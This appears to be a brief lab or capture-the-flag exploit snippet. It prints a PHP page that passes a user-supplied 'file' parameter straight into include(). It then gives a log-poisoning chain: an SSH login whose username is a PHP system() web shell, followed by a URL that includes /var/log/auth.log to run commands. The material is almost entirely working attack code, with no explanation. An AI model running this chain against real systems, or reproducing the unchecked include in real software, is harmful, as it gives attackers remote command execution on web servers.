`cat /var/www/html/lfi/lfi.php`
```php
<?php
   $file = $_GET['file'];
   if(isset($file))
   {
       include("$file");
   }
   else
   {
       include("index.php");
   }
   ?>
```
```bash
ssh '<?php system($_GET['c']); ?>'@$VIP
http://$VIP/lfi/lfi.php?file=/var/log/auth.log&c=ifconfig
```